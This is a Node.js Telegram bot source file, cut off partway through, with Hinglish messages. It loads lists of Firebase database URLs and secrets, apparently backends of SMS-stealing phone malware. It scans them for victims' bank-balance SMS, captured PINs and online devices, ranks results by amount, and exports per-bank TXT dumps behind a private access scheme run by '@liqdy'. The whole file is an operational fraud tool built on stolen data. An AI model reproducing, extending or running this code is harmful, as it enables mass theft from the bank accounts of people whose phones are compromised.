#!/usr/bin/env node
import { Telegraf, Input } from 'telegraf';
import { existsSync, mkdirSync } from 'fs';
import { join } from 'path';
import { parseTxtCredentials, fetchAllPanels } from './lib/panelCore.mjs';
import { parseSearchCommand, runSearch, searchHelpText } from './lib/searchRunner.mjs';
import { runFirebaseScan } from './lib/panelScan.mjs';
import { removePanelsFromList, urlsFromRemoveText } from './lib/panelRemove.mjs';
import { normalizeFirebaseUrl } from './lib/panelCore.mjs';
import {
  loadUserPanels,
  saveUserPanels,
  ensureUserPanelsStore,
  ownerTelegramId,
  isBotOwner,
} from './lib/userPanels.mjs';
import {
  canUseBot,
  grantAccess,
  revokeAccess,
  listAuthorized,
  isPublicCommand,
  isOwnerAuthCommand,
} from './lib/accessControl.mjs';
import {
  tryStartJob,
  endJob,
  maxConcurrentUsers,
  busyUsersLabel,
  activeJobCount,
  getJobKind,
} from './lib/runSlots.mjs';
import {
  extractSearchKeywords,
  tierFromRest,
  optsFromWizard,
  statusKeyboard,
  daysKeyboard,
  pinKeyboard,
  sortKeyboard,
  wizardMessage,
  editWizardStep,
} from './lib/searchWizard.mjs';
import {
  runBankConnectionsScan,
  buildConnectionsSummary,
  buildConnectionsKeyboard,
  buildConnectionsFullTxt,
  buildConnectionsTxt,
  filterConnectionsByBank,
  filterConnectionsByDays,
  buildDaysKeyboard,
  dayLabel,
} from './lib/bankConnections.mjs';
import {
  bankWizardMessage,
  bankStatusKeyboard,
  bankDaysKeyboard,
  bankPinKeyboard,
  bankStartKeyboard,
  editBankWizardStep,
  optsFromBankWizard,
  defaultBankConnectOpts,
} from './lib/bankConnectWizard.mjs';
import { downloadDocumentText } from './lib/telegramFile.mjs';

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const DATA_DIR = process.env.BOT_DATA_DIR || join(process.cwd(), '.bot-data');
const SEARCH_CACHE = new Map();
const SEARCH_ABORT = new Map();
const SEARCH_WIZARD = new Map();
const BANK_CONN_CACHE = new Map();
const BANK_CONN_RUN = new Map();
const BANK_FORCE_STOP = new Map();
const BANK_CONN_WIZARD = new Map();
const BANK_CONN_TTL_MS = 3 * 60 * 60 * 1000;

if (!TOKEN) {
  console.error('TELEGRAM_BOT_TOKEN missing. See BOT-START-HI.md');
  process.exit(1);
}

if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
ensureUserPanelsStore(DATA_DIR);

const ownerNote =
  ownerTelegramId() != null
    ? `Owner panels isolate OK (ID ${ownerTelegramId()}).`
    : 'Set BOT_OWNER_TELEGRAM_ID for legacy 16k migrate.';

function uid(ctx) {
  return ctx.from?.id;
}

function getPanels(userId) {
  return loadUserPanels(DATA_DIR, userId);
}

function setPanels(userId, panels) {
  saveUserPanels(DATA_DIR, userId, panels);
}

function mergePanels(userId, found) {
  const current = getPanels(userId);
  const before = current.length;
  const map = new Map(current.map(p => [p.url.toLowerCase(), p]));
  for (const p of found) map.set(p.url.toLowerCase(), p);
  const next = [...map.values()];
  setPanels(userId, next);
  return { next, added: next.length - before, total: next.length };
}

const bot = new Telegraf(TOKEN);

function denyNoAccess(ctx) {
  const u = uid(ctx);
  return ctx.reply(
    '━━━━━━━━━━━━━━━━━━━━\n' +
      '🔐 PRIVATE BOT\n' +
      '━━━━━━━━━━━━━━━━━━━━\n\n' +
      '🚫 Public access band\n' +
      'Is bot ko sirf owner ya authorized users chala sakte hain.\n' +
      'Kisi aur ko Acess Lena Padega Boss\n\n' +
      '👤 Tera Telegram ID\n' +
      `${u}\n\n` +
      '📩 Access ke liye contact\n' +
      '@liqdy\n\n' +
      'Auth milne ke baad: apni .txt + addtxt — nayi list, alag panels.',
  );
}

bot.use(async (ctx, next) => {
  const u = uid(ctx);
  if (!u) return next();
  if (ctx.callbackQuery) {
    if (!canUseBot(DATA_DIR, u)) {
      await ctx.answerCbQuery('Private bot — access @liqdy se lo', { show_alert: true });
      return;
    }
    return next();
  }
  const text = ctx.message?.text || '';
  if (isPublicCommand(text)) return next();
  if (isOwnerAuthCommand(text) && isBotOwner(u)) return next();
  if (!canUseBot(DATA_DIR, u)) {
    if (ctx.callbackQuery) {
      await ctx.answerCbQuery('Private bot — access @liqdy se lo', { show_alert: true });
      return;
    }
    if (text.startsWith('/')) return denyNoAccess(ctx);
    return denyNoAccess(ctx);
  }
  return next();
});

bot.start(ctx => {
  const u = uid(ctx);
  if (!canUseBot(DATA_DIR, u)) return denyNoAccess(ctx);
  const n = getPanels(u).length;
  if (isBotOwner(u)) {
    return ctx.reply(
      '👑 *Owner* @liqdy\n\n' +
        `ID: \`${u}\`\n` +
        `Panels: *${n}*\n\n` +
        '👥 `/auth <id>` · `/authlist` · `/unauth <id>`\n\n' +
        '📩 .txt + `addtxt` / `removefb`\n' +
        '🔎 `/search` · 🏦 `/bankconnect` · `/fbscan` · /done',
      { parse_mode: 'Markdown' }
    );
  }
  ctx.reply(
    '✅ *Auth Success*\n' +
      'By Owner @liqdy\n\n' +
      `ID: \`${u}\`\n` +
      `Panels: *${n}*\n\n` +
      '📩 .txt + `addtxt` / `removefb`\n' +
      '🔎 `/search` · 🏦 `/bankconnect` · `/fbscan` · /done',
    { parse_mode: 'Markdown' }
  );
});

bot.command('myid', ctx => {
  ctx.reply(`Tera Telegram ID: \`${uid(ctx)}\``, { parse_mode: 'Markdown' });
});

bot.command('authhelp', ctx => {
  if (!isBotOwner(uid(ctx))) return ctx.reply('Sirf owner.');
  ctx.reply(
    '👑 *Owner auth*\n\n' +
      '`/auth 123456789` — user allow\n' +
      '`/auth` (reply to user message) — ID se allow\n' +
      '`/unauth 123456789` — hatao\n' +
      '`/authlist` — sab authorized\n\n' +
      `Naye user ko *empty* list — owner ka Firebase kabhi share nahi hota.\nMax authorized: *${process.env.BOT_MAX_AUTHORIZED || '10'}* | Ek saath scan: *${maxConcurrentUsers()}*`,
    { parse_mode: 'Markdown' }
  );
});

function slotBusyReply(ctx, slot) {
  if (slot.reason === 'self_busy') {
    return ctx.reply('Pehle /done bhejo ya apna scan khatam hone do.');
  }
  return ctx.reply(
    `⏳ Abhi *${slot.busy}/${slot.cap}* log bot use kar rahe (ek time max ${slot.cap}).\n1–2 min baad dubara try karo ya /done.`,
    { parse_mode: 'Markdown' }
  );
}

bot.command('authlist', ctx => {
  if (!isBotOwner(uid(ctx))) return ctx.reply('Sirf owner.');
  const { owner, guests } = listAuthorized(DATA_DIR);
  const lines = ['👑 Owner: `' + (owner || 'BOT_OWNER_TELEGRAM_ID set karo') + '`', '', 'Authorized users:'];
  if (!guests.length) lines.push('(koi nahi)');
  else guests.forEach((id, i) => lines.push(`${i + 1}. \`${id}\` — panels: ${getPanels(id).length}`));
  ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
});

bot.command('auth', async ctx => {
  if (!isBotOwner(uid(ctx))) return ctx.reply('Sirf owner cmd.');
  let target = ctx.message.text.replace(/^\/auth\s*/i, '').trim();
  if (!target && ctx.message.reply_to_message?.from?.id) {
    target = String(ctx.message.reply_to_message.from.id);
  }
  const tid = parseInt(target, 10);
  if (!Number.isFinite(tid) || tid <= 0) {
    return ctx.reply('Usage: `/auth 123456789` ya user ke reply pe `/auth`', { parse_mode: 'Markdown' });
  }
  const r = grantAccess(DATA_DIR, tid);
  if (!r.ok) return ctx.reply(r.error || 'Auth fail');
  const toUser =
    '✅ *Auth Success*\n' +
    'By Owner @liqdy\n\n' +
    'Ab /start karo · apni .txt + `addtxt` bhejo.';
  try {
    await ctx.telegram.sendMessage(tid, toUser, { parse_mode: 'Markdown' });
  } catch (_) {
  }
  ctx.reply(
    r.already
      ? `ℹ️ \`${tid}\` pehle se authorized.`
      : `✅ \`${tid}\` authorized · user ko notify bhej diya.`,
    { parse_mode: 'Markdown' }
  );
});

bot.command('unauth', ctx => {
  if (!isBotOwner(uid(ctx))) return ctx.reply('Sirf owner.');
  const target = ctx.message.text.replace(/^\/unauth\s*/i, '').trim();
  const tid = parseInt(target, 10);
  if (!Number.isFinite(tid)) return ctx.reply('`/unauth 123456789`', { parse_mode: 'Markdown' });
  const r = revokeAccess(DATA_DIR, tid);
  if (!r.ok) return ctx.reply(r.error);
  ctx.reply(`🚫 \`${tid}\` access band. (Uske panels file safe rahegi.)`, { parse_mode: 'Markdown' });
});

bot.command('status', ctx => {
  const u = uid(ctx);
  const panels = getPanels(u);
  const cached = SEARCH_CACHE.get(u);
  const withKey = panels.filter(p => p.key).length;
  ctx.reply(
    `👤 ID: \`${u}\`\n` +
      `Total panels (tere): *${panels.length}*\n` +
      `Auth key wale: ${withKey} | Sirf URL: ${panels.length - withKey}\n` +
      `Last search devices: ${cached?.devices?.length ?? 0}`,
    { parse_mode: 'Markdown' }
  );
});

bot.command('add', async ctx => {
  const u = uid(ctx);
  const text = ctx.message.text.replace(/^\/add\s*/i, '').trim();
  const parts = text.split(/[|,]/);
  if (parts.length < 2) {
    return ctx.reply('Format: /add https://xxx.firebaseio.com|secret');
  }
  const found = parseTxtCredentials(`${parts[0]}\n${parts[1]}`);
  if (!found.length) return ctx.reply('URL/key invalid.');
  const { added, total } = mergePanels(u, found);
  ctx.reply(`✅ ${added} naye (tere total: ${total})`);
});

bot.on('document', async ctx => {
  const u = uid(ctx);
  const cap = (ctx.message.caption || '').toLowerCase();
  if (cap.includes('removefb') || cap === 'rm') {
    try {
      const text = await downloadDocumentText(ctx, ctx.message.document);
      const urls = urlsFromRemoveText(text);
      if (!urls.length) return ctx.reply('File mein Firebase URL nahi mila.');
      const panels = getPanels(u);
      const { panels: next, removed } = removePanelsFromList(panels, urls);
      setPanels(u, next);
      return ctx.reply(`🗑 Hatae: *${removed}*\nTere panels: *${next.length}*`, {
        parse_mode: 'Markdown',
      });
    } catch (e) {
      return ctx.reply('File fail: ' + e.message);
    }
  }
  if (!cap.includes('addtxt') && !cap.includes('/fb') && cap !== 'fb') {
    return ctx.reply('Caption: `addtxt` | `removefb`', { parse_mode: 'Markdown' });
  }
  try {
    const text = await downloadDocumentText(ctx, ctx.message.document);
    const found = parseTxtCredentials(text);
    if (!found.length) return ctx.reply('File mein Firebase nahi mila.');
    const { added, total } = mergePanels(u, found);
    ctx.reply(
      `📂 ${found.length} firebases · ${added} naye\nTera total: *${total}*`,
      { parse_mode: 'Markdown' }
    );
  } catch (e) {
    ctx.reply('File fail: ' + e.message);
  }
});

function startSearchWizard(ctx, rest, isBankHigh = false) {
  const keywords = extractSearchKeywords(rest);
  SEARCH_WIZARD.set(ctx.from.id, {
    keywords,
    tier: tierFromRest(rest, isBankHigh),
    status: null,
    days: null,
    pin: null,
    sort: null,
  });
  return ctx.reply(wizardMessage({ keywords, tier: tierFromRest(rest, isBankHigh) }, 1), {
    parse_mode: 'Markdown',
    ...statusKeyboard(),
  });
}

async function executeSearch(ctx, opts) {
  const userId = uid(ctx);
  const panels = getPanels(userId);
  if (!panels.length) {
    return ctx.reply('Pehle `addtxt` se *apna* panels add karo.', { parse_mode: 'Markdown' });
  }
  if (SEARCH_ABORT.get(userId) === 'running') {
    return ctx.reply('Pehle /done bhejo ya wait karo.');
  }
  const slot = tryStartJob(userId, 'search');
  if (!slot.ok) return slotBusyReply(ctx, slot);
  SEARCH_ABORT.set(userId, 'running');
  const kw = (opts.keywords || ['avl/bal', 'bank']).join(', ');
  const status = await ctx.reply(`⚡ Scan *${panels.length}* Firebase (tere list)...\n📌 ${kw}`, {
    parse_mode: 'Markdown',
  });

  const abort = () => SEARCH_ABORT.get(userId) !== 'running';
  let lastProgEdit = 0;
  try {
    const out = await runSearch(panels, opts, prog => {
      if (abort()) return;
      const now = Date.now();
      const isLast =
        prog.panelsDone >= prog.panelsTotal && prog.panelsTotal > 0;
      if (!isLast && now - lastProgEdit < 2500) return;
      lastProgEdit = now;
      const msg = `⏳ DBs ${prog.panelsDone}/${prog.panelsTotal}\nSMS scan: ${prog.devices} · match: ${prog.matched}`;
      ctx.telegram.editMessageText(ctx.chat.id, status.message_id, undefined, msg).catch(() => {});
    });

    if (abort()) {
      SEARCH_ABORT.delete(userId);
      return;
    }

    const pinLbl = opts.pinBoth ? '🔄 Both (mix)' : opts.pinOnly ? '✅ With PIN' : '❌ Without PIN';
    const onlineLbl = opts.bothStatus ? '🔄 Both' : opts.online ? '🟢 Online' : '⚫ Offline';
    const sortLbl = out.tier.label.includes('LOW->HIGH') ? '💰 Low→High' : '💰 High→Low';
    const dayLbl = opts.days === 0 ? 'All time' : `Last ${opts.days} days`;

    const fname = `sms_avlbal_bank_${Date.now()}.txt`;
    await ctx.replyWithDocument(Input.fromBuffer(Buffer.from(out.text, 'utf8'), fname));

    await ctx.telegram.editMessageText(
      ctx.chat.id,
      status.message_id,
      undefined,
      `✅ Done! ${kw} | ${onlineLbl} | ${pinLbl} | ${sortLbl} | ${dayLbl}\n` +
        `📊 SMS: ${out.stats.sms} · TXT devices: ${out.stats.devices}\n` +
        `🔎 DBs: ${out.stats.panelsDone}/${out.stats.panelsTotal} · SMS devices: ${out.stats.scanned} · TXT: ${out.stats.devices}\n` +
        `⏱ ${(out.elapsed / 1000).toFixed(0)}s · 📄 File upar ☝️`
    );

    SEARCH_CACHE.set(userId, { devices: out.results, at: Date.now(), search: opts });
    SEARCH_WIZARD.delete(userId);
  } catch (e) {
    await ctx.telegram
      .editMessageText(ctx.chat.id, status.message_id, undefined, '❌ ' + e.message)
      .catch(() => {});
  } finally {
    SEARCH_ABORT.delete(userId);
    endJob(userId);
  }
}

bot.command('search', async ctx => {
  const text = ctx.message.text.trim();
  const rest = text.replace(/^\/search\s*/i, '').trim();
  if (!rest) {
    return ctx.reply(searchHelpText(), { parse_mode: 'Markdown' });
  }
  if (/\bnow\b/i.test(rest)) {
    runDetached(executeSearch(ctx, parseSearchCommand(text)), 'search');
    return;
  }
  await startSearchWizard(ctx, rest, false);
});

bot.command('searchbank', async ctx => {
  const text = ctx.message.text.trim();
  const rest = text.replace(/^\/searchbank\s*/i, '').trim();
  if (!rest) {
    return ctx.reply('🏦 `/searchbank bank online` → tap steps', { parse_mode: 'Markdown' });
  }
  if (/\bnow\b/i.test(rest)) {
    runDetached(executeSearch(ctx, parseSearchCommand(text)), 'searchbank');
    return;
  }
  await startSearchWizard(ctx, rest || 'bank', true);
});

bot.action(/^sw\|st\|(online|offline|both)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = SEARCH_WIZARD.get(ctx.from.id);
  if (!w) {
    return ctx.answerCbQuery('Pehle /search bhejo', { show_alert: true });
  }
  w.status = ctx.match[1];
  SEARCH_WIZARD.set(ctx.from.id, w);
  await editWizardStep(ctx, w, 2, daysKeyboard);
});

bot.action(/^sw\|day\|(\d+)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = SEARCH_WIZARD.get(ctx.from.id);
  if (!w?.status) {
    return ctx.answerCbQuery('Step 1 pehle', { show_alert: true });
  }
  w.days = parseInt(ctx.match[1], 10);
  SEARCH_WIZARD.set(ctx.from.id, w);
  await editWizardStep(ctx, w, 3, pinKeyboard);
});

bot.action(/^sw\|pin\|(with|without|both)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = SEARCH_WIZARD.get(ctx.from.id);
  if (!w?.status || w.days === null || w.days === undefined) {
    return ctx.answerCbQuery('Days choose karo', { show_alert: true });
  }
  w.pin = ctx.match[1];
  SEARCH_WIZARD.set(ctx.from.id, w);
  await editWizardStep(ctx, w, 4, sortKeyboard);
});

bot.action(/^sw\|sort\|(low|high|mixed)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = SEARCH_WIZARD.get(ctx.from.id);
  if (!w?.pin) return ctx.answerCbQuery('PIN step', { show_alert: true });
  w.sort = ctx.match[1];
  if (w.sort === 'mixed') w.tier = 'mixed_all';
  else if (w.sort === 'high') w.tier = w.tier === 'bank70k' ? 'bank70k' : 'high_low';
  else w.tier = 'low_high';
  SEARCH_WIZARD.set(ctx.from.id, w);
  await editWizardStep(ctx, w, 4, sortKeyboard);
});

bot.action(/^sw\|go\|start$/, async ctx => {
  await ctx.answerCbQuery('Search start...');
  const w = SEARCH_WIZARD.get(ctx.from.id);
  if (!w?.status || w.days === null || w.days === undefined || !w.pin) {
    return ctx.answerCbQuery('Status → Days → PIN complete karo', { show_alert: true });
  }
  if (!w.sort) {
    w.sort = 'mixed';
    w.tier = 'mixed_all';
  }
  if (w.sort === 'mixed') w.tier = 'mixed_all';
  else if (w.sort === 'high' && w.tier !== 'bank70k') w.tier = 'high_low';
  else if (w.sort === 'low') w.tier = 'low_high';
  try {
    await ctx.editMessageText(
      wizardMessage(w, 4) + '\n\n⚡ *Search start* — tera Firebase list scan...',
      { parse_mode: 'Markdown' }
    );
  } catch (_) {}
  executeSearch(ctx, optsFromWizard(w)).catch(err => {
    console.error('wizard search', err);
    ctx.reply('❌ Search: ' + (err?.message || err)).catch(() => {});
  });
});

bot.command(['scan', 'find'], ctx => {
  ctx.reply(
    'Use:\n🔎 `/search` — SMS bank search\n' +
      '🏦 `/connections` — wizard: online/offline · days · PIN · TXT\n' +
      '🔥 `/fbscan` — Firebase online report',
    { parse_mode: 'Markdown' }
  );
});

/** Long scans — handler return turant; warna 1 user poora bot block kar deta hai. */
function runDetached(promise, label = 'job') {
  promise.catch(err => console.error(label, err));
}

function bankCacheFor(userId) {
  const c = BANK_CONN_CACHE.get(userId);
  if (!c) return null;
  if (Date.now() - c.at > BANK_CONN_TTL_MS) {
    BANK_CONN_CACHE.delete(userId);
    return null;
  }
  return c;
}

async function sendBankTxt(ctx, records, title, fnamePrefix, { scan, filterOpts } = {}) {
  const body = buildConnectionsTxt(records, title, scan, filterOpts);
  await ctx.replyWithDocument(
    Input.fromBuffer(Buffer.from(body, 'utf8'), `${fnamePrefix}_${Date.now()}.txt`)
  );
}

async function deliverBankConnect(ctx, statusMsgId, out, panels, partial = false, filterOpts = null) {
  const userId = uid(ctx);
  const exportOpts = filterOpts || out.scanOpts || defaultBankConnectOpts();
  const payload = {
    ...out,
    panelsCount: panels.length,
    scanOpts: exportOpts,
    at: Date.now(),
  };
  BANK_CONN_CACHE.set(userId, payload);
  let summary = buildConnectionsSummary(out, `TXT · ${panels.length} FB`).slice(0, 3900);
  if (partial) summary = `⚠️ Partial scan — jo mila wahi:\n\n${summary}`;
  const keyboard = buildConnectionsKeyboard(out.banks, out.byBank);

  if (statusMsgId) {
    await ctx.telegram
      .editMessageText(
        ctx.chat.id,
        statusMsgId,
        undefined,
        `✅ Done · 🔗 ${out.stats.connectionCount} bank links${partial ? ' (partial)' : ''}`
      )
      .catch(() => {});
  }

  if (out.connections.length) {
    const body = buildConnectionsFullTxt(out, exportOpts, `TXT · ${panels.length} FB`);
    await ctx.replyWithDocument(
      Input.fromBuffer(Buffer.from(body, 'utf8'), `connections_all_${Date.now()}.txt`)
    );
  }
  await ctx.reply(summary, keyboard);
  if (!out.connections.length && !partial) {
    await ctx.reply('⚠️ Koi bank connection nahi mila — inbox / vault check karo.');
  }
}

function startBankConnectWizard(ctx) {
  const panels = getPanels(uid(ctx));
  if (!panels.length) {
    return ctx.reply('Pehle `addtxt` se *apna* panels add karo.', { parse_mode: 'Markdown' });
  }
  BANK_CONN_WIZARD.set(uid(ctx), {
    status: null,
    days: null,
    pin: null,
    panelsCount: panels.length,
  });
  return ctx.reply(bankWizardMessage({ panelsCount: panels.length }, 1), {
    parse_mode: 'Markdown',
    ...bankStatusKeyboard(),
  });
}

async function executeBankConnect(ctx, scanOpts = defaultBankConnectOpts()) {
  const userId = uid(ctx);
  const panels = getPanels(userId);
  if (!panels.length) {
    return ctx.reply('Pehle `addtxt` se *apna* panels add karo.', { parse_mode: 'Markdown' });
  }
  if (SEARCH_ABORT.get(userId) === 'running') {
    return ctx.reply('Pehle /done bhejo ya wait karo.');
  }
  const slot = tryStartJob(userId, 'bankconnect');
  if (!slot.ok) return slotBusyReply(ctx, slot);
  SEARCH_ABORT.set(userId, 'running');
  BANK_CONN_WIZARD.delete(userId);
  const statusLbl = scanOpts.bothStatus
    ? 'Both'
    : scanOpts.offline
      ? 'Offline'
      : 'Online';
  const pinLbl = scanOpts.pinBoth ? 'PIN mix' : scanOpts.pinOnly ? 'With PIN' : 'Without PIN';
  const dayLbl = scanOpts.days === 0 ? 'All time' : `${scanOpts.days}d SMS`;
  const status = await ctx.reply(
    `🏦 Bank connect — *${panels.length}* FB\n` +
      `🎛 ${statusLbl} · ${dayLbl} · ${pinLbl}\n` +
      `⚡ Max *10* device/panel · khali inbox → backup restore\n` +
      '`/done` = ruko + TXT + buttons',
    { parse_mode: 'Markdown' }
  );
  BANK_CONN_RUN.set(userId, { statusMsgId: status.message_id, panels: panels.length });
  BANK_FORCE_STOP.delete(userId);
  const stall = { count: 0, at: Date.now() };
  let lastEdit = 0;
  try {
    const panelParallel = Math.max(16, 32 - activeJobCount() * 3);
    const out = await runBankConnectionsScan(
      panels,
      prog => {
      if (SEARCH_ABORT.get(userId) !== 'running' || BANK_FORCE_STOP.get(userId)) return;
      if (prog.panelsDone > stall.count) {
        stall.count = prog.panelsDone;
        stall.at = Date.now();
      } else if (
        prog.panelsTotal > 0 &&
        prog.panelsDone >= prog.panelsTotal - 50 &&
        Date.now() - stall.at > 40_000
      ) {
        BANK_FORCE_STOP.set(userId, true);
      }
      const now = Date.now();
      if (now - lastEdit < 2000 && prog.panelsDone < prog.panelsTotal) return;
      lastEdit = now;
      ctx.telegram
        .editMessageText(
          ctx.chat.id,
          status.message_id,
          undefined,
          `⏳ DBs ${prog.panelsDone}/${prog.panelsTotal}\n🟢 Online: ${prog.onlineTotal.toLocaleString('en-IN')} · 🔗 Bank links: ${prog.connections}` +
            (prog.smsRestored ? `\n♻️ SMS restore: ${prog.smsRestored}` : '')
        )
        .catch(() => {});
      },
      {
        panelParallel,
        scanOpts,
        shouldAbort: () =>
          BANK_FORCE_STOP.get(userId) || SEARCH_ABORT.get(userId) !== 'running',
        onSnapshot: snap => {
          if (snap?.connections?.length) {
            BANK_CONN_CACHE.set(userId, { ...snap, panelsCount: panels.length, at: Date.now() });
          }
        },
      }
    );

    const userStopped = SEARCH_ABORT.get(userId) !== 'running';
    const partial = userStopped || out.stats.aborted || out.stats.panelsProcessed < panels.length;
    if (partial && !out.connections.length) {
      const cached = bankCacheFor(userId);
      if (cached?.connections?.length) {
        await deliverBankConnect(ctx, status.message_id, cached, panels, true, scanOpts);
        return;
      }
    }
    const deliverOut = { ...out, scanOpts };
    await deliverBankConnect(ctx, status.message_id, deliverOut, panels, partial, scanOpts);
  } catch (e) {
    await ctx.telegram
      .editMessageText(ctx.chat.id, status.message_id, undefined, '❌ ' + e.message)
      .catch(() => {});
    const cached = bankCacheFor(userId);
    if (cached?.connections?.length) {
      await deliverBankConnect(ctx, status.message_id, cached, panels, true, scanOpts).catch(
        () => {}
      );
    }
  } finally {
    SEARCH_ABORT.delete(userId);
    BANK_CONN_RUN.delete(userId);
    BANK_FORCE_STOP.delete(userId);
    endJob(userId);
  }
}

bot.command(['bankconnect', 'connections', 'freshconnect'], ctx => {
  const text = ctx.message.text.trim();
  if (/\bnow\b/i.test(text)) {
    runDetached(executeBankConnect(ctx, defaultBankConnectOpts()), 'bankconnect');
    return;
  }
  startBankConnectWizard(ctx);
});

bot.action(/^bw\|st\|(online|offline|both)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = BANK_CONN_WIZARD.get(uid(ctx));
  if (!w) return ctx.answerCbQuery('Pehle /connections bhejo', { show_alert: true });
  w.status = ctx.match[1];
  BANK_CONN_WIZARD.set(uid(ctx), w);
  await editBankWizardStep(ctx, w, 2, bankDaysKeyboard);
});

bot.action(/^bw\|day\|(\d+)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = BANK_CONN_WIZARD.get(uid(ctx));
  if (!w?.status) return ctx.answerCbQuery('Step 1 pehle', { show_alert: true });
  w.days = parseInt(ctx.match[1], 10);
  BANK_CONN_WIZARD.set(uid(ctx), w);
  await editBankWizardStep(ctx, w, 3, bankPinKeyboard);
});

bot.action(/^bw\|pin\|(with|without|both)$/, async ctx => {
  await ctx.answerCbQuery();
  const w = BANK_CONN_WIZARD.get(uid(ctx));
  if (!w?.status || w.days === null || w.days === undefined) {
    return ctx.answerCbQuery('Days choose karo', { show_alert: true });
  }
  w.pin = ctx.match[1];
  BANK_CONN_WIZARD.set(uid(ctx), w);
  await editBankWizardStep(ctx, w, 4, bankStartKeyboard);
});

bot.action(/^bw\|go\|start$/, async ctx => {
  await ctx.answerCbQuery('Scan start...');
  const w = BANK_CONN_WIZARD.get(uid(ctx));
  if (!w?.status || w.days === null || w.days === undefined || !w.pin) {
    return ctx.answerCbQuery('Status → Days → PIN complete karo', { show_alert: true });
  }
  const scanOpts = optsFromBankWizard(w);
  try {
    await ctx.editMessageText(
      bankWizardMessage(w, 4) + '\n\n⚡ *Scan start* — bank connections...',
      { parse_mode: 'Markdown' }
    );
  } catch (_) {}
  runDetached(executeBankConnect(ctx, scanOpts), 'bankconnect');
});

bot.action(/^bc\|all$/, async ctx => {
  const cache = bankCacheFor(uid(ctx));
  if (!cache?.connections?.length) {
    await ctx.answerCbQuery('Pehle /bankconnect', { show_alert: true });
    return;
  }
  await ctx.answerCbQuery('All banks TXT');
  await sendBankTxt(ctx, cache.connections, `All Banks (${cache.connections.length})`, 'connections_all', {
    scan: cache,
    filterOpts: cache.scanOpts,
  });
});

bot.action(/^bc\|i\|(\d+)$/, async ctx => {
  const idx = parseInt(ctx.match[1], 10);
  const cache = bankCacheFor(uid(ctx));
  if (!cache?.banks?.length) {
    await ctx.answerCbQuery('Pehle /bankconnect', { show_alert: true });
    return;
  }
  const bank = cache.banks[idx];
  if (!bank) {
    await ctx.answerCbQuery('Invalid', { show_alert: true });
    return;
  }
  const subset = filterConnectionsByBank(cache.connections, bank);
  await ctx.answerCbQuery(`${bank} · ${subset.length}`);
  const safe = bank.replace(/[^\w]+/g, '_').slice(0, 24);
  await sendBankTxt(ctx, subset, `${bank} (${subset.length})`, `bank_${safe}`, {
    scan: cache,
    filterOpts: cache.scanOpts,
  });
});

bot.action(/^bc\|d\|(all|i,\d+)\|(\d+)$/, async ctx => {
  const bankToken = ctx.match[1];
  const days = parseInt(ctx.match[2], 10);
  const cache = bankCacheFor(uid(ctx));
  if (!cache?.connections?.length) {
    await ctx.answerCbQuery('Cache expire — dubara /bankconnect', { show_alert: true });
    return;
  }
  await ctx.answerCbQuery('TXT...');
  let records = cache.connections;
  let bankName = 'All banks';
  if (bankToken.startsWith('i,')) {
    const idx = parseInt(bankToken.split(',')[1], 10);
    bankName = cache.banks[idx] || 'Bank';
    records = filterConnectionsByBank(records, bankName);
  }
  records = filterConnectionsByDays(records, days);
  const title = `${bankName} — ${dayLabel(days)} (${records.length})`;
  const safe = bankName.replace(/[^\w]+/g, '_').slice(0, 20);
  await sendBankTxt(ctx, records, title, `bank_${safe}_${days || 'all'}d`);
});

bot.action('bc|back', async ctx => {
  await ctx.answerCbQuery();
  const cache = bankCacheFor(uid(ctx));
  if (!cache?.banks?.length) return;
  const summary = buildConnectionsSummary(cache, `TXT · ${cache.panelsCount || '?' } FB`).slice(0, 3900);
  await ctx.reply(summary, buildConnectionsKeyboard(cache.banks, cache.byBank));
});

bot.command('fb', ctx => {
  const n = getPanels(uid(ctx)).length;
  ctx.reply(`📩 .txt + \`fb\` caption · Tere panels: ${n}`, { parse_mode: 'Markdown' });
});

bot.command('done', async ctx => {
  const userId = uid(ctx);
  const kind = getJobKind(userId);
  const wasRunning = SEARCH_ABORT.get(userId) === 'running';
  SEARCH_ABORT.delete(userId);
  SEARCH_WIZARD.delete(userId);
  BANK_CONN_WIZARD.delete(userId);

  BANK_FORCE_STOP.set(userId, true);
  if (wasRunning && kind === 'bankconnect') {
    const cached = bankCacheFor(userId);
    const run = BANK_CONN_RUN.get(userId);
    const panels = getPanels(userId);
    if (cached?.connections?.length) {
      await ctx.reply(`✅ Scan roka · 🔗 *${cached.connections.length}* links — total TXT + bank buttons:` , {
        parse_mode: 'Markdown',
      });
      await deliverBankConnect(ctx, run?.statusMsgId, cached, panels, true);
      BANK_CONN_RUN.delete(userId);
      endJob(userId);
      return;
    }
  }

  endJob(userId);
  BANK_CONN_RUN.delete(userId);
  ctx.reply(`✅ Tere panels: ${getPanels(userId).length}\n/search · /bankconnect`);
});

async function executeFetch(ctx) {
  const userId = uid(ctx);
  const panels = getPanels(userId);
  if (!panels.length) return ctx.reply('Pehle addtxt.');
  const slot = tryStartJob(userId, 'fetch');
  if (!slot.ok) return slotBusyReply(ctx, slot);
  const status = await ctx.reply(`⚡ Fetch ${panels.length} panels (tere)... · busy ${busyUsersLabel()}`);
  try {
    const devices = await fetchAllPanels(panels, {
      batch: 35,
      onProgress(done, total, count) {
        if (done % 25 === 0 || done === total) {
          ctx.telegram
            .editMessageText(ctx.chat.id, status.message_id, undefined, `${done}/${total} · ${count} devices`)
            .catch(() => {});
        }
      },
    });
    SEARCH_CACHE.set(userId, { devices, at: Date.now() });
    const on = devices.filter(d => d.status).length;
    await ctx.telegram.editMessageText(
      ctx.chat.id,
      status.message_id,
      undefined,
      `✅ ${devices.length} devices | ${on} online`
    );
  } catch (e) {
    await ctx.telegram.editMessageText(ctx.chat.id, status.message_id, undefined, e.message);
  } finally {
    endJob(userId);
  }
}

bot.command('fetch', ctx => {
  runDetached(executeFetch(ctx), 'fetch');
});

bot.command('online', ctx => {
  const cached = SEARCH_CACHE.get(ctx.from.id);
  if (!cached?.devices?.length) return ctx.reply('Pehle /search.');
  const online = cached.devices.filter(d => d.status);
  ctx.reply(`Online: ${online.length}`);
});

bot.command('removefb', async ctx => {
  const userId = uid(ctx);
  const panels = getPanels(userId);
  const arg = ctx.message.text.replace(/^\/removefb\s*/i, '').trim();
  if (!arg || arg === 'help') {
    return ctx.reply(
